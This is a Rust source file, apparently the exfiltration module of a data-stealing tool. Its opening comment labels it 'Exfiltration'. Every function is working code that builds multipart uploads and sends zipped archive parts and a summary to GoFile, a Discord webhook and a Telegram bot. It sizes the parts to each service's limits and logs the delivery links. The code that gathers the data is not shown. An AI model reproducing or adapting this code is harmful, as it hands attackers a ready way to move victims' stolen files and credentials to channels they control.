//! Exfiltration: GoFile, Discord webhook, Telegram bot. Best effort.

use std::path::Path;

use crate::config::Config;
use crate::util;

struct Multipart {
    boundary: String,
    body: Vec<u8>,
}

impl Multipart {
    fn new() -> Self {
        Self { boundary: format!("----svc{}", util::random_tag()), body: Vec::new() }
    }

    fn text(&mut self, name: &str, value: &str) {
        self.body.extend_from_slice(
            format!("--{}\r\nContent-Disposition: form-data; name=\"{name}\"\r\n\r\n{value}\r\n", self.boundary)
                .as_bytes(),
        );
    }

    fn file(&mut self, name: &str, filename: &str, data: &[u8]) {
        self.body.extend_from_slice(
            format!(
                "--{}\r\nContent-Disposition: form-data; name=\"{name}\"; filename=\"{filename}\"\r\nContent-Type: application/zip\r\n\r\n",
                self.boundary
            )
            .as_bytes(),
        );
        self.body.extend_from_slice(data);
        self.body.extend_from_slice(b"\r\n");
    }

    fn finish(mut self) -> (String, Vec<u8>) {
        self.body.extend_from_slice(format!("--{}--\r\n", self.boundary).as_bytes());
        (format!("multipart/form-data; boundary={}", self.boundary), self.body)
    }
}

fn post(url: &str, content_type: &str, body: &[u8]) -> Result<String, String> {
    match ureq::post(url).set("Content-Type", content_type).send_bytes(body) {
        Ok(response) => response.into_string().map_err(|e| e.to_string()),
        Err(ureq::Error::Status(code, response)) => {
            Err(format!("HTTP {code}: {}", response.into_string().unwrap_or_default()))
        }
        Err(err) => Err(err.to_string()),
    }
}

fn gofile_server() -> Option<String> {
    let body = ureq::get("https://api.gofile.io/servers").call().ok()?.into_string().ok()?;
    let json: serde_json::Value = serde_json::from_str(&body).ok()?;
    json.get("data")?.get("servers")?.get(0)?.get("name")?.as_str().map(str::to_string)
}

fn upload_gofile(cfg: &Config, part: &Path) -> Result<String, String> {
    let data = std::fs::read(part).map_err(|e| e.to_string())?;
    let name = part.file_name().unwrap_or_default().to_string_lossy().to_string();
    let mut form = Multipart::new();
    form.text("token", &cfg.gofile_token);
    form.text("folderId", &cfg.gofile_folder);
    form.file("file", &name, &data);
    let (content_type, body) = form.finish();

    let server = gofile_server().unwrap_or_else(|| "store1".into());
    let url = if server == "store1" {
        "https://store1.gofile.io/uploadFile".to_string()
    } else {
        format!("https://{server}.gofile.io/contents/uploadfile")
    };
    let response = post(&url, &content_type, &body)?;
    let json: serde_json::Value = serde_json::from_str(&response).map_err(|e| e.to_string())?;
    if json.get("status").and_then(|v| v.as_str()) != Some("ok") {
        return Err(format!("gofile: {response}"));
    }
    json.get("data")
        .and_then(|d| d.get("downloadPage"))
        .and_then(|v| v.as_str())
        .map(str::to_string)
        .ok_or_else(|| "gofile: no link".into())
}

fn upload_discord(cfg: &Config, parts: &[std::path::PathBuf], summary: &str) -> Vec<String> {
    let mut links = Vec::new();
    let head: String = summary.lines().next().unwrap_or("").chars().take(1800).collect();
    let mut intro = Multipart::new();
    intro.text("payload_json", &format!("{{\"content\":\"{head}\"}}"));
    let (content_type, body) = intro.finish();
    let _ = post(&cfg.discord_webhook, &content_type, &body);

    for part in parts {
        let Ok(data) = std::fs::read(part) else { continue };
        let name = part.file_name().unwrap_or_default().to_string_lossy().to_string();
        let mut form = Multipart::new();
        form.text("payload_json", &format!("{{\"content\":\"{name}\"}}"));
        form.file("files[0]", &name, &data);
        let (content_type, body) = form.finish();
        match post(&cfg.discord_webhook, &content_type, &body) {
            Ok(_) => links.push(format!("discord:{name}")),
            Err(err) => util::log(&format!("discord {name}: {err}")),
        }
    }
    links
}

fn upload_telegram(cfg: &Config, parts: &[std::path::PathBuf], summary: &str) -> Vec<String> {
    let base = format!("https://api.telegram.org/bot{}/", cfg.telegram_token);
    let mut links = Vec::new();

    let mut message = Multipart::new();
    message.text("chat_id", &cfg.telegram_chat);
    message.text("text", &summary.chars().take(3500).collect::<String>());
    let (content_type, body) = message.finish();
    let _ = post(&format!("{base}sendMessage"), &content_type, &body);

    for part in parts {
        let Ok(data) = std::fs::read(part) else { continue };
        let name = part.file_name().unwrap_or_default().to_string_lossy().to_string();
        let mut form = Multipart::new();
        form.text("chat_id", &cfg.telegram_chat);
        form.text("caption", &name);
        form.file("document", &name, &data);
        let (content_type, body) = form.finish();
        match post(&format!("{base}sendDocument"), &content_type, &body) {
            Ok(_) => links.push(format!("telegram:{name}")),
            Err(err) => util::log(&format!("telegram {name}: {err}")),
        }
    }
    links
}

pub struct Delivery {
    pub channel: &'static str,
    pub result: Result<Vec<String>, String>,
}

pub fn deliver(cfg: &Config, parts: &[std::path::PathBuf], summary: &str) -> Vec<Delivery> {
    let mut results = Vec::new();
    if !cfg.gofile_token.is_empty() {
        let outcome: Result<Vec<String>, String> = parts.iter().map(|p| upload_gofile(cfg, p)).collect();
        results.push(Delivery { channel: "gofile", result: outcome });
    }
    if !cfg.discord_webhook.is_empty() {
        results.push(Delivery { channel: "discord", result: Ok(upload_discord(cfg, parts, summary)) });
    }
    if !cfg.telegram_token.is_empty() && !cfg.telegram_chat.is_empty() {
        results.push(Delivery { channel: "telegram", result: Ok(upload_telegram(cfg, parts, summary)) });
    }
    for delivery in &results {
        match &delivery.result {
            Ok(links) => util::log(&format!("{} links: {}", delivery.channel, links.join(", "))),
            Err(err) => util::log(&format!("{} failed: {err}", delivery.channel)),
        }
    }
    results
}

pub fn part_size(cfg: &Config) -> u64 {
    if !cfg.discord_webhook.is_empty() {
        return 7 * 1024 * 1024;
    }
    if !cfg.telegram_token.is_empty() {
        return 45 * 1024 * 1024;
    }
    (cfg.part_mb.max(1) as u64) * 1024 * 1024
}
